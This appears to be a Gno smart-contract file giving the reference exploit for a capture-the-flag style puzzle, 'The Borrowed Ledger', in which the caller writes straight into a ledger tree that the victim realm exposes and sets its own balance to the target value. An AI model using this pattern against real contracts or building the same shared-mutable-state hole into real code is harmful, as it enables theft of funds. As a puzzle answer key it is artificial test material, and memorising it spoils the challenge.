// Package heist02 is the reference exploit for Cask 2, The Borrowed Ledger.
// SPOILER: write into the tree the victim lent out.
package heist02

import ledger "gno.land/r/nym-tavernheist001/cellar/ledger/v1"

// Run sets the calling player's balance to the target.
func Run(cur realm) {
	me := cur.Previous().Address()
	ledger.Book(me).Set(me.String(), ledger.Target)
}
